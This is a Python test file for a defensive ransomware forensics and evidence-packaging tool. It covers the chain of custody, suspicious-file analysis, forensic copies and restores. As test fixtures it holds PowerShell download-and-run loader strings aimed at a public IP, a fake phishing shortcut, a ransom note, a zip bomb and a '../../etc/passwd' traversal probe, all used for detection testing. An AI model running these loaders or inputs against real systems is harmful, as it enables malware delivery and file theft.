#!/usr/bin/env python3
# SPDX-License-Identifier: AGPL-3.0-or-later
# Copyright (C) 2026 José Murillo Rajo · OCTOPUS Zero-Touch (ver LICENSE y NOTICE)
"""Pruebas de la Sala de Análisis, cadena de custodia, análisis anti-bomba, broker y paquete policial."""
import hashlib
import io
import json
import os
import sqlite3
import sys
import tempfile
import zipfile
import glob
import time
from pathlib import Path

RAIZ = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(RAIZ / "lib"))
sys.path.insert(0, str(RAIZ / "agentes"))
sys.path.insert(0, str(RAIZ / "herramientas"))

import analisis_basico as ab
import custodia
import zerotouch_agent as za
import paquete_policia as pp
import pyzipper

try:
    sys.stdout.reconfigure(encoding="utf-8", errors="replace")
except (AttributeError, ValueError):
    pass
FALLOS = []


def chk(cond: bool, nombre: str, extra=""):
    print(("PASS " if cond else "FAIL ") + nombre, "" if cond else extra)
    if not cond:
        FALLOS.append(nombre)


tmp = Path(tempfile.mkdtemp(prefix="oct_sala_"))
db = str(tmp / "test.db")
custodia.DATA_DIR = tmp / "data"
with sqlite3.connect(db) as c:
    c.execute("CREATE TABLE incidents (id INTEGER PRIMARY KEY, hostname TEXT)")
    c.execute("INSERT INTO incidents (id, hostname) VALUES (1, 'PC-ANA')")
custodia.init(db)

# 1. Cadena de custodia encadenada y detección de manipulación
custodia.registrar(db, 1, "sistema", "DETECCION", "", "señuelo tocado")
custodia.registrar(db, 1, "sistema", "COPIA_FORENSE", "snap123", "ok")
custodia.registrar(db, 1, "admin@192.168.1.5", "ANALISIS", "a" * 64, "rapido")
ok, msg = custodia.verificar_cadena(db, 1)
chk(ok and len(custodia.listar(db, 1)) == 3, "cadena de custodia íntegra", msg)
# Desde el programa no se puede cambiar ni borrar un eslabón
for sql in ("UPDATE custodia_incidentes SET detalle = 'editado' WHERE seq = 2", "DELETE FROM custodia_incidentes"):
    try:
        with sqlite3.connect(db) as c:
            c.execute(sql)
        chk(False, "la base de datos impide tocar la cadena: " + sql.split()[0])
    except sqlite3.DatabaseError:
        chk(True, "la base de datos impide tocar la cadena: " + sql.split()[0])
# Y si alguien lo hace a mano (quitando la protección), la verificación lo descubre
with sqlite3.connect(db) as c:
    c.execute("DROP TRIGGER custodia_sin_cambios")
    c.execute("UPDATE custodia_incidentes SET detalle = 'editado' WHERE incidente_id = 1 AND seq = 2")
ok2, msg2 = custodia.verificar_cadena(db, 1)
chk(not ok2 and "#2" in msg2, "detecta manipulación en SQLite", msg2)

# 2. Firma Ed25519 + constructor RFC 3161 DER
datos = b"manifiesto de prueba\n"
firma = custodia.firmar_bytes(datos, tmp / "data")
chk(custodia.verificar_firma_bytes(datos, firma), "firma Ed25519 válida")
chk(not custodia.verificar_firma_bytes(datos + b"x", firma), "firma Ed25519 rechaza alteración")
tsq, nonce = custodia.construir_tsq_sha256(hashlib.sha256(datos).digest())
chk(tsq[0] == 0x30 and hashlib.sha256(datos).digest() in tsq and nonce > 0, "solicitud RFC 3161 DER válida")

# 3. Análisis estático: doble extensión, .lnk, PDF con /JS, IOCs y bomba ZIP sin extraer a disco
res_nota = ab.analizar_bytes(
    b"Your files have been encrypted. Pay 0.5 BTC to bc1qw508d6qejxtdg4y5r3zarvary0c5xw7kv8f3t4 via http://abcdefghijklmnop.onion/pay",
    "LEEME_RESCATE.txt",
)
chk(res_nota["sospechoso"] and res_nota["iocs"]["onions"] and res_nota["iocs"]["carteras"],
    "detecta nota de rescate, .onion y cartera BTC", res_nota)

res_pdf = ab.analizar_bytes(b"%PDF-1.7\n1 0 obj << /OpenAction 2 0 R /JS (app.alert(1)) >> endobj", "factura.pdf")
chk(res_pdf["sospechoso"] and len(res_pdf["pdf"]) >= 2, "detecta PDF con /OpenAction y /JS", res_pdf)

lnk_fake = b"\x4c\x00\x00\x00\x01\x14\x02\x00" + "powershell -enc SQBFAFgA http://185.220.101.7/a.ps1".encode("utf-16le")
res_lnk = ab.analizar_bytes(lnk_fake, "Factura.pdf.lnk")
chk(res_lnk["sospechoso"] and "powershell" in res_lnk["lnk"].lower() and "185.220.101.7" in res_lnk["iocs"]["ips"],
    "detecta .lnk phishing con PowerShell e IP pública", res_lnk)

# Bomba ZIP (2 MB de ceros comprimidos a ~2 KB -> ratio > 100:1)
zb = io.BytesIO()
with zipfile.ZipFile(zb, "w", compression=zipfile.ZIP_DEFLATED) as zf:
    zf.writestr("bomba.txt", b"\x00" * (2 * 1024 * 1024))
res_zip = ab.analizar_bytes(zb.getvalue(), "adjunto.zip")
chk(res_zip["comprimido"]["bomba_descompresion"] is True and res_zip["sospechoso"],
    "frena bomba de descompresión sin extraer a disco", res_zip["comprimido"])

# 4. El análisis en un proceso aparte (como en el Windows del servidor) da lo mismo y nunca escribe la muestra
import sandbox_cliente as sbx
antes = set(os.listdir(tempfile.gettempdir()))
res_sub = sbx.analizar_en_memoria(lnk_fake, "Factura.pdf.lnk")
chk(res_sub.get("aislamiento") == "proceso_en_memoria" and res_sub["sha256"] == res_lnk["sha256"],
    "análisis en proceso aparte, en memoria", res_sub.get("aislamiento"))
import analisis_basico as _ab
_carg = _ab.analizar_bytes(b"IEX (New-Object Net.WebClient).DownloadString('http://185.220.101.7/x')", "cargador.ps1")
chk(_carg["nivel_riesgo"] == "alto" and any("descarga algo de internet" in m for m in _carg["motivos"]),
    "un cargador (IEX + DownloadString) sale como riesgo alto", _carg["motivos"])
res_cif = sbx.analizar_en_memoria(os.urandom(4096), "documento_1.txt.locked")
chk(res_cif.get("aislamiento") == "proceso_en_memoria" and any("extensión típica" in m for m in res_cif.get("motivos", []))
    and not any("\ufffd" in m for m in res_cif.get("motivos", [])),
    "los motivos del proceso aparte llegan con sus tildes (en Windows salía «extensi�n»)", res_cif.get("motivos"))
nuevos = [n for n in set(os.listdir(tempfile.gettempdir())) - antes if "Factura" in n]
chk(not nuevos, "la muestra no se escribe en el disco", nuevos)

# 5. Manifiesto de adquisición en el equipo
carp_ev = tmp / "equipo"
carp_ev.mkdir()
(carp_ev / "malo.ps1").write_text("Invoke-WebRequest http://185.220.101.9/x", encoding="utf-8")
adq = za._f_recoger(tmp / "evid", "PC-ANA", "1", [str(carp_ev)], [str(carp_ev / "malo.ps1")])
man_adq = json.loads((tmp / "evid" / "MANIFIESTO_ADQUISICION.json").read_text(encoding="utf-8"))
h_malo = hashlib.sha256((carp_ev / "malo.ps1").read_bytes()).hexdigest()
chk(adq["total_archivos"] >= 1 and any(a["sha256"] == h_malo for a in man_adq["archivos_adquiridos"])
    and man_adq["adquisicion_inicio_utc"].endswith("Z") and man_adq["volatiles"],
    "manifiesto SHA-256 calculado en el equipo (hora UTC y datos del momento)", adq)
chk(hashlib.sha256((tmp / "evid" / "MANIFIESTO_ADQUISICION.json").read_bytes()).hexdigest() == adq["sha256_manifiesto"],
    "la huella del manifiesto cuadra")

# 5b. «Conservar para denuncia» impide destruir las pruebas
import incidentes
db2 = str(tmp / "panel.db")
incidentes.init(db2)
with sqlite3.connect(db2) as c:
    c.execute("INSERT INTO incidents (id, hostname, snapshot_forense, retencion_legal) VALUES (9, 'PC-ANA', 'abcd', 1)")
ok_d, msg_d = incidentes.destruir_forense(9)
chk(not ok_d and "denuncia" in msg_d, "con «Conservar para denuncia» no se pueden destruir las pruebas", msg_d)
incidentes._paso(9, "Prueba de paso", True, "detalle")
chk(any(e["accion"] == "OK: Prueba de paso" for e in custodia.listar(db2, 9)), "cada paso queda en la cadena de custodia")

# 6. Paquete policial en dos capas (con lectura simulada desde cuarentena, sin restic ni Internet)
custodia.registrar(db, 2, "sistema", "DETECCION", "", "ransomware")
muestras_fake = {
    "/C/Users/ana/malo.ps1": b"Invoke-Expression (New-Object Net.WebClient).DownloadString('http://185.220.101.9/p')",
    "/evid/01_procesos_cmdline.txt": b"powershell.exe -enc AAA",
}
_leer_de_verdad = pp.sbx.leer_de_cuarentena
pp.sbx.leer_de_cuarentena = lambda _b, _e, _s, ruta, limite=50_000_000: muestras_fake[ruta]
custodia.TSA_URL_DEFECTO = ""  # sin Internet en la prueba
ruta_zip, clave, res_p = pp.generar_paquete_policia(
    db, {"id": 2, "hostname": "PC-ANA", "detectado": "2026-12-29T12:00:00Z", "origen": "agente",
         "motivo": "señuelo modificado", "snapshot_forense": "abcd1234", "snapshot_restaurado": "11112222"},
    [res_nota], "restic", {}, ["/C/Users/ana/malo.ps1"], ["/evid/01_procesos_cmdline.txt"],
    (tmp / "evid" / "MANIFIESTO_ADQUISICION.json").read_bytes(), "admin@192.168.1.5", tmp / "out",
)
with zipfile.ZipFile(ruta_zip, "r") as zout:
    nombres = set(zout.namelist())
    chk("00_LEEME_POLICIA_Y_DENUNCIA.txt" in nombres and "01_ACTA_CADENA_CUSTODIA.txt" in nombres
        and "06_MANIFIESTO_SHA256.sha256" in nombres and "07_FIRMA_SERVIDOR.sig" in nombres
        and "10_MUESTRAS_CIFRADAS.zip" in nombres, "paquete policial contiene todas las capas", nombres)
    chk(clave.encode() not in zout.read("00_LEEME_POLICIA_Y_DENUNCIA.txt"), "la contraseña NO va dentro del ZIP")
    # Verificar 06_MANIFIESTO_SHA256.sha256 archivo por archivo (equivalente a sha256sum -c)
    man = zout.read("06_MANIFIESTO_SHA256.sha256").decode("utf-8")
    ok_sha = all(hashlib.sha256(zout.read(nom)).hexdigest() == h
                 for h, nom in (l.split("  ", 1) for l in man.splitlines() if l.strip()))
    chk(ok_sha, "06_MANIFIESTO_SHA256.sha256 verifica todos los archivos del paquete")
    chk(custodia.verificar_firma_bytes(zout.read("06_MANIFIESTO_SHA256.sha256"),
                                       json.loads(zout.read("07_FIRMA_SERVIDOR.sig"))),
        "firma Ed25519 del paquete policial válida")
    # Verificar que 10_MUESTRAS_CIFRADAS.zip está cifrado AES-256 y se abre con la contraseña
    with pyzipper.AESZipFile(io.BytesIO(zout.read("10_MUESTRAS_CIFRADAS.zip")), "r") as zc:
        try:
            zc.read("C/Users/ana/malo.ps1")
            chk(False, "las muestras sin contraseña no se pueden leer")
        except RuntimeError:
            chk(True, "las muestras sin contraseña no se pueden leer")
        zc.setpassword(clave.encode("utf-8"))
        chk(zc.read("C/Users/ana/malo.ps1") == muestras_fake["/C/Users/ana/malo.ps1"],
            "con la contraseña las muestras salen idénticas byte a byte")

pp.sbx.leer_de_cuarentena = _leer_de_verdad
custodia.TSA_URL_DEFECTO = ""

# 7. De verdad, con restic: la sala examina en memoria y el paquete sale entero (si restic está instalado)
import shutil as _sh
import mantenimiento as _m
restic = _m.restic_bin()
if os.path.isfile(restic) or _sh.which("restic"):
    boveda = tmp / "boveda"
    repo = boveda / "octopus-cuarentena"
    os.environ.update(OCTOPUS_BOVEDA_DIR=str(boveda), RESTIC_PASSWORD_CUARENTENA="clave-de-prueba",
                      RESTIC_REPOSITORY_CUARENTENA="rest:https://127.0.0.1:1/octopus-cuarentena")
    os.environ["OCTOPUS_DATA"] = str(tmp / "data")
    renv = dict(os.environ, RESTIC_REPOSITORY=str(repo), RESTIC_PASSWORD="clave-de-prueba",
                RESTIC_CACHE_DIR=str(tmp / "cache"))
    import subprocess as _sp
    _sp.run([restic, "init"], env=renv, capture_output=True, timeout=120)
    equipo = tmp / "pc_atacado"
    (equipo / "Documentos").mkdir(parents=True)
    (equipo / "Documentos" / "LEEME_RESCATE.txt").write_bytes(
        b"Pay 1 BTC to bc1qw508d6qejxtdg4y5r3zarvary0c5xw7kv8f3t4 http://abcdefghijklmnop.onion/pay")
    (equipo / "Documentos" / "Factura.pdf.lnk").write_bytes(lnk_fake)
    (equipo / "Documentos" / "foto.jpg").write_bytes(b"\xff\xd8\xff" + b"x" * 1000)
    # un ataque «grande»: más archivos cifrados que el tope de la sala (en la prueba, 40) y lo que recogió el agente
    incidentes.SALA_MAX_ARCHIVOS = 40
    (equipo / "Cifrados").mkdir()
    for n in range(60):
        (equipo / "Cifrados" / f"doc{n}.docx.locked").write_bytes(os.urandom(300))
    forense_dir = equipo / "estado" / "forense" / "20"
    forense_dir.mkdir(parents=True)
    (forense_dir / "MANIFIESTO_ADQUISICION.json").write_text('{"esquema": "octopus.forense.adquisicion.v1"}', encoding="utf-8")
    (forense_dir / "01_procesos_cmdline.txt").write_text("evil.exe --c2 abcdefghijklmnop.onion", encoding="utf-8")
    r = _sp.run([restic, "backup", str(equipo), "--json", "--tag", "forense"], env=renv, capture_output=True,
                text=True, encoding="utf-8", errors="replace", timeout=300)
    snap = [json.loads(l) for l in r.stdout.splitlines() if '"summary"' in l][0]["snapshot_id"]
    incidentes.SANDBOX_ROOT = str(tmp / "sala")
    with sqlite3.connect(db2) as c:
        c.execute("INSERT INTO incidents (id, hostname, snapshot_forense, detectado, motivo, origen, evidencias) VALUES "
                  "(20, 'PC-ANA', ?, ?, 'señuelo cambiado', 'agente', ?)",
                  (snap, "2026-12-29T12:00:00+00:00",
                   json.dumps([str(equipo / "Documentos" / "LEEME_RESCATE.txt")])))
    antes = {p.name for p in Path(tempfile.gettempdir()).iterdir()}
    ok_s, msg_s = incidentes.preparar_sala(20)
    idx = incidentes.indice(20)
    nombres = {a["ruta"].rsplit("/", 1)[-1]: a for a in idx}
    chk(ok_s and "LEEME_RESCATE.txt" in nombres and nombres["LEEME_RESCATE.txt"]["sospechoso"]
        and "señalado por el detector" in nombres["LEEME_RESCATE.txt"]["motivos"], "la sala se prepara con restic", msg_s)
    chk(len(idx) <= incidentes.SALA_MAX_ARCHIVOS and not [a for a in idx if "/forense/20/" in a["ruta"]]
        and len(incidentes.resumen_sala(20).get("forense") or []) == 2,
        "lo que recogió el agente va aparte (no se pierde por el tope de la sala)", incidentes.resumen_sala(20).get("forense"))
    chk(not any(p.is_file() and p.name not in ("indice.json", "sala.json") for p in (tmp / "sala" / "20").iterdir()),
        "en la sala solo queda el índice (ninguna muestra en el disco)", list((tmp / "sala" / "20").iterdir()))
    chk(not [n for n in {p.name for p in Path(tempfile.gettempdir()).iterdir()} - antes if "Factura" in n or "LEEME" in n],
        "nada de la muestra en la carpeta temporal")
    lnk_ruta = nombres["Factura.pdf.lnk"]["ruta"]
    det = incidentes.ver_archivo(20, lnk_ruta)
    chk("powershell" in det["lnk"].lower() and det["sha256"] == hashlib.sha256(lnk_fake).hexdigest(),
        "examinar un archivo de la sala (en memoria)", det.get("lnk"))
    try:
        incidentes.ver_archivo(20, "../../etc/passwd")
        chk(False, "no deja leer algo que no está en la sala")
    except ValueError:
        chk(True, "no deja leer algo que no está en la sala")
    claves = []
    chk(incidentes.paquete_policia_fondo(20, actor="prueba", guardar_clave=claves.append), "el paquete se prepara aparte")
    chk(not incidentes.paquete_policia_fondo(20, actor="prueba"), "dos clics: un solo paquete")
    for _ in range(600):
        if not incidentes.paquete_estado(20)["haciendo"]:
            break
        time.sleep(0.5)
    est_p = incidentes.paquete_estado(20)
    chk(claves and est_p.get("sha256_zip") and not est_p.get("error"), "el paquete queda listo con su huella", est_p)
    zip_p, clave_p = incidentes.paquete_policia(20, actor="prueba")
    chk(len(glob.glob(str(tmp / "sala" / "20" / "*_policia.zip"))) == 1
        and not glob.glob(str(tmp / "sala" / "20" / "*.tmp")), "solo queda el último paquete y ningún temporal")
    chk(bool(zip_p) and os.path.isfile(zip_p), "paquete para la policía desde la sala real", clave_p)
    if zip_p:
        with zipfile.ZipFile(zip_p) as z:
            with pyzipper.AESZipFile(io.BytesIO(z.read("10_MUESTRAS_CIFRADAS.zip"))) as zc:
                zc.setpassword(clave_p.encode())
                dentro = [n for n in zc.namelist() if n.endswith("Factura.pdf.lnk")]
                chk(not [n for n in zc.namelist() if "/forense/" in n], "los datos del agente no van como «virus»")
                chk(dentro and zc.read(dentro[0]) == lnk_fake, "las muestras van cifradas e idénticas", zc.namelist())
            nombres_zip = set(z.namelist())
            chk("05_MANIFIESTO_ADQUISICION.json" in nombres_zip
                and "09_EVIDENCIAS_VOLATILES/01_procesos_cmdline.txt" in nombres_zip
                and "09_EVIDENCIAS_VOLATILES/MANIFIESTO_ADQUISICION.json" not in nombres_zip,
                "el paquete lleva el manifiesto y los datos del momento aunque el ataque tocara cientos de archivos",
                sorted(n for n in nombres_zip if n.startswith(("05", "09"))))
            man_z = z.read("06_MANIFIESTO_SHA256.sha256").decode("utf-8")
            chk(all(hashlib.sha256(z.read(nom)).hexdigest() == h for h, nom in
                    (l.split("  ", 1) for l in man_z.splitlines() if l.strip())),
                "las huellas del paquete cuadran (también la de las muestras cifradas)")
            iocs_txt = z.read("03_IOCS_Y_INDICADORES.txt").decode("utf-8")
            chk("bc1qw508d6qejxtdg4y5r3zarvary0c5xw7kv8f3t4" in iocs_txt and "185.220.101.7" in iocs_txt,
                "las pistas (cartera, IP) van en el paquete", iocs_txt[:400])
    ok_c, txt_c = custodia.verificar_cadena(db2, 20)
    chk(ok_c and any(e["accion"] == "PAQUETE_POLICIA_LISTO" for e in custodia.listar(db2, 20)),
        "todo queda en la cadena de custodia", txt_c)
    # La copia forense del agente: solo lo del ataque y lo cambiado hace poco (antes copiaba todo C:\Users y en un
    # portátil normal tardaba más de una hora: la copia caducaba y el equipo se quedaba aislado sin restaurar)
    pc2 = tmp / "pc2"
    (pc2 / "viejo").mkdir(parents=True)
    (pc2 / "viejo" / "foto_2019.jpg").write_bytes(b"x" * 5000)
    os.utime(pc2 / "viejo" / "foto_2019.jpg", (time.time() - 30 * 86400, time.time() - 30 * 86400))
    (pc2 / "cifrado.docx.locked").write_bytes(os.urandom(500))
    za.STATE_DIR = tmp / "estado_agente"
    cfg_f = {"restic_repository_cuarentena": str(tmp / "cuarentena_agente"), "password_restic": "x",
             "backup_paths": [str(pc2)], "hostname": "PC-PRUEBA"}
    za.restic_bin = lambda: restic
    # (la carpeta temporal de Windows está en las exclusiones de las copias normales, pero NO en la forense: el virus
    #  suele estar justo ahí)
    ventana = za.F_VENTANA
    za.F_VENTANA = -1     # (en Linux no se puede poner una fecha de creación antigua: así nada cuenta como reciente)
    rf = za.copia_forense(cfg_f, "33", [str(pc2 / "cifrado.docx.locked")])
    za.F_VENTANA = ventana
    renv2 = dict(os.environ, RESTIC_REPOSITORY=str(tmp / "cuarentena_agente"), RESTIC_PASSWORD="x",
                 RESTIC_CACHE_DIR=str(tmp / "cache"))
    en_copia = _sp.run([restic, "ls", rf.get("snapshot_id") or "latest"], env=renv2, capture_output=True, text=True,
                       encoding="utf-8", errors="replace").stdout if rf.get("status") == "success" else ""
    chk(rf.get("status") == "success" and "cifrado.docx.locked" in en_copia and "MANIFIESTO_ADQUISICION.json" in en_copia
        and "foto_2019.jpg" not in en_copia,
        "copia forense: lo del ataque y lo reciente, no todo el disco (rápida)", (rf, en_copia[-600:]))
    # Con muchos archivos cambiados (más que el tope de huellas) van todos en la copia, y la ventana llega hasta la
    # copia limpia que se va a restaurar («desde»)
    tope_h = za.F_MAX_ARCH
    za.F_MAX_ARCH = 3
    for n in range(8):
        (pc2 / f"nuevo_{n}.txt").write_text("x", encoding="utf-8")
    rf2 = za.copia_forense(cfg_f, "34", [], desde="2026-01-01T10:00:00.123456789+01:00")
    za.F_MAX_ARCH = tope_h
    man34 = json.loads((tmp / "estado_agente" / "forense" / "34" / "MANIFIESTO_ADQUISICION.json").read_text(encoding="utf-8"))
    en_copia2 = _sp.run([restic, "ls", rf2.get("snapshot_id") or "latest"], env=renv2, capture_output=True, text=True,
                        encoding="utf-8", errors="replace").stdout if rf2.get("status") == "success" else ""
    chk(all(f"nuevo_{n}.txt" in en_copia2 for n in range(8)) and len(man34["archivos_adquiridos"]) <= 3
        and man34["ventana_segundos"] > 300 * 86400 and man34["busqueda_completa"],
        "todo lo cambiado desde la copia limpia va en la copia forense (aunque pase del tope de huellas)",
        (rf2.get("status"), man34.get("ventana_segundos"), en_copia2[-300:]))
    casos = {r"C:\Users\ana\AppData\Local\Temp\dropper.tmp": False, r"C:\Users\ana\AppData\Local": False,
             r"C:\Users\ana\AppData\Local\Google\Chrome\User Data": True,
             r"C:\Users\ana\AppData\Local\Microsoft\Outlook\ana.ost": True,
             r"C:\Users\ana\VirtualBox VMs\w10\w10.vdi": True, r"C:\Users\ana\Documents\factura.docx": False,
             r"C:\Users\ana\AppData\Local\Temporary Internet Files\x.dat": True}
    malos = {k: v for k, v in casos.items() if za._excluida_forense(k, za.EXCLUSIONES_WINDOWS) != v}
    chk(not malos, "copia forense: entra la carpeta temporal; fuera discos virtuales, Outlook y el resto de AppData\\Local",
        malos)
    # Restauración rápida tras el ataque: solo lo que cambió y lo que el virus borró (antes bajaba la copia entera)
    pc3 = tmp / "pc3"
    (pc3 / "docs").mkdir(parents=True)
    (pc3 / "docs" / "a.txt").write_text("original A", encoding="utf-8")
    (pc3 / "docs" / "b.txt").write_text("original B", encoding="utf-8")
    (pc3 / "docs" / "sin_tocar.txt").write_text("igual", encoding="utf-8")
    (pc3 / "docs" / "Factura [2026].txt").write_text("factura", encoding="utf-8")   # corchetes: comodines en restic
    (pc3 / "docs" / "borrador [v2.txt").write_text("borrador", encoding="utf-8")
    (pc3 / "docs" / "tarde.txt").write_text("original tarde", encoding="utf-8")
    (pc3 / "docs" / "solo_lectura.txt").write_text("original RO", encoding="utf-8")
    cfg_m = {"restic_repository": str(tmp / "principal"), "password_restic": "x", "backup_paths": [str(pc3)],
             "hostname": "PC-PRUEBA", "restic_repository_cuarentena": str(tmp / "cuarentena_agente")}
    renv3 = dict(os.environ, RESTIC_REPOSITORY=str(tmp / "principal"), RESTIC_PASSWORD="x",
                 RESTIC_CACHE_DIR=str(tmp / "cache"))
    _sp.run([restic, "init"], env=renv3, capture_output=True, timeout=120)
    rb = _sp.run([restic, "backup", str(pc3), "--json"], env=renv3, capture_output=True, text=True,
                 encoding="utf-8", errors="replace", timeout=300)
    snap3 = [json.loads(l) for l in rb.stdout.splitlines() if '"summary"' in l][0]["snapshot_id"]
    (pc3 / "docs" / "a.txt").write_text("CIFRADO", encoding="utf-8")         # el ataque cambia uno,
    (pc3 / "docs" / "b.txt").unlink()                                        # borra otro
    (pc3 / "docs" / "b.txt.locked").write_bytes(os.urandom(64))              # y deja uno nuevo
    (pc3 / "docs" / "Factura [2026].txt").write_text("CIFRADO!", encoding="utf-8")
    (pc3 / "docs" / "borrador [v2.txt").unlink()
    (pc3 / "docs" / "solo_lectura.txt").write_text("CIFRADO RO", encoding="utf-8")
    os.chmod(pc3 / "docs" / "solo_lectura.txt", 0o444)
    za.copia_forense(cfg_m, "41", [str(pc3 / "docs" / "b.txt.locked")])
    time.sleep(1.1)
    (pc3 / "docs" / "tarde.txt").write_text("CIFRADO DESPUÉS DE LA FORENSE", encoding="utf-8")   # no está en la lista
    (pc3 / "docs" / "tarde.txt.locked").write_bytes(os.urandom(32))
    za.suspender_detector = lambda *_a, **_k: None
    za.aceptar_senuelos_actuales = lambda: None
    _pat_antes = za._patrones_excluidos            # en Windows la prueba vive en Temp, que las copias no guardan
    za._patrones_excluidos = lambda _c: []
    try:
        rl = za.restaurar_limpio(cfg_m, snap3, "41")
    finally:
        za._patrones_excluidos = _pat_antes
    chk(rl.get("status") == "success" and rl["resultados"][0].get("rapida")
        and (pc3 / "docs" / "a.txt").read_text(encoding="utf-8") == "original A"
        and (pc3 / "docs" / "b.txt").read_text(encoding="utf-8") == "original B"
        and not (pc3 / "docs" / "b.txt.locked").exists()
        and (pc3 / "docs" / "Factura [2026].txt").read_text(encoding="utf-8") == "factura"
        and (pc3 / "docs" / "borrador [v2.txt").read_text(encoding="utf-8") == "borrador"
        and (pc3 / "docs" / "tarde.txt").read_text(encoding="utf-8") == "original tarde"
        and not (pc3 / "docs" / "tarde.txt.locked").exists()
        and (pc3 / "docs" / "solo_lectura.txt").read_text(encoding="utf-8") == "original RO"
        and (pc3 / "docs" / "sin_tocar.txt").read_text(encoding="utf-8") == "igual"
        and list(Path(rl["cuarentena"]).rglob("b.txt.locked")),
        "restauración rápida: devuelve lo cambiado y lo borrado y aparta lo nuevo (sin bajar la copia entera)", rl)
    incidentes._preparar_y_apuntar(9)          # copia forense que no existe
    chk(incidentes.error_sala(9) and not incidentes.sala_preparada(9), "si la sala falla, queda el aviso OCT-SALA-01",
        incidentes.error_sala(9))
    import avisos as _av
    chk(_av.ficha("OCT-SALA-01", detalle="x")["titulo"] and _av.ficha("OCT-SALA-02", detalle="x")["titulo"],
        "los avisos nuevos están en el catálogo")
else:
    print("(sin restic: se salta la prueba con una copia de verdad)")

# 8. Las páginas del panel (incidente y sala) se ven bien con lo nuevo
os.environ.update(DB_PATH=str(tmp / "web.db"), ADMIN_PASSWORD="ClaveInicialDePrueba-123", PANEL_HTTPS="0")
import admin_panel as ap
from flask import render_template, session as _ses
inc_web = {"id": 5, "hostname": "PC-ANA", "estado": "contenido", "motivo": "señuelo", "detectado": "2026-12-29T12:00:00Z",
           "origen": "agente", "aislado": 1, "pasos": [], "evidencias": ["C:\\x.exe"], "snapshot_forense": "abcd",
           "retencion_legal": 1, "clave_paquete": None}
with ap.app.test_request_context("/incidentes/5"):
    _ses["role"] = "admin"
    h = render_template("incidente.html", inc=inc_web, sala=True, preparando=None,
                        resumen_sala={"examinados": 3, "total_en_copia": 9}, cadena_ok=True, cadena_txt="ok",
                        paquete={"clave": "CLAVE-XYZ", "listo": True, "haciendo": False, "sha256_zip": "abc123", "sello_ok": False}, archivos=[])
    chk("Volver a preparar el paquete" in h and "Paquete listo" in h and "CLAVE-XYZ" in h and "abc123" in h and "Conservando para denuncia" in h
        and "Destruir copia forense" not in h, "página del incidente: paquete, contraseña y pruebas protegidas")
    det = {"ruta": "C/x.lnk", "tipo": "Acceso directo", "sha256": "a" * 64, "entropia": 3.1, "nivel_riesgo": "alto",
           "motivos": ["doble extensión"], "lnk": "powershell -enc", "pe": None, "hex": "00", "strings": "", "yara": "",
           "iocs": {"ips": ["185.220.101.7"], "carteras": ["bc1q..."]}}
    h2 = render_template("sala.html", inc=inc_web, archivos=[dict(det, sospechoso=True, tamano=10)], detalle=det,
                         error=None, resumen_sala={"examinados": 1, "total_en_copia": 2})
    chk("Pistas del atacante" in h2 and "185.220.101.7" in h2 and "Terminal" not in h2,
        "página de la sala: pistas para la denuncia y sin terminal")
base_html = (RAIZ / "templates" / "base.html").read_text(encoding="utf-8")
chk(base_html.index("document.querySelectorAll('main table')") > base_html.index('<main class="page">')
    and base_html.index("data-progreso-sid") > base_html.index('<main class="page">') if "data-progreso-sid" in base_html else True,
    "los scripts que buscan dentro de la página van después de ella (si no, no encuentran nada)")
chk("@media screen and (max-width: 760px)" in base_html, "al imprimir no se ven las tarjetas del móvil")
chk(incidentes.ultima_limpia([{"id": "vm1", "tags": ["vm"]}, {"id": "bd1", "tags": ["bd"]}, {"id": "n1", "tags": []}])["id"]
    == "n1", "la copia «sana» para recuperar archivos nunca es la de una máquina virtual o una base de datos")
chk("(document.querySelector('dialog[open]') || document.body).appendChild(fondo)" in base_html,
    "el «¿Seguro?» sale encima de una ventana abierta (en «Recuperar» quedaba debajo y el botón no hacía nada)")
chk("data-menu-btn" in base_html and "td:nth-child(n+3)" not in base_html and "tabla-movil" in base_html,
    "en el móvil: menú ☰ y las tablas como tarjetas (ya no se esconden columnas ni el botón «Abrir»)")
chk('href="{{ url_for(\'incidente\', inc_id=i.id) }}"><strong>' in
    (RAIZ / "templates" / "incidentes.html").read_text(encoding="utf-8"), "el nombre del equipo abre el incidente")
chk("/incidentes/<int:inc_id>/sala/ejecutar" not in {r.rule for r in ap.app.url_map.iter_rules()},
    "ya no se pueden ejecutar comandos en la sala")

print("FALLOS:", FALLOS or "ninguno")
sys.exit(1 if FALLOS else 0)
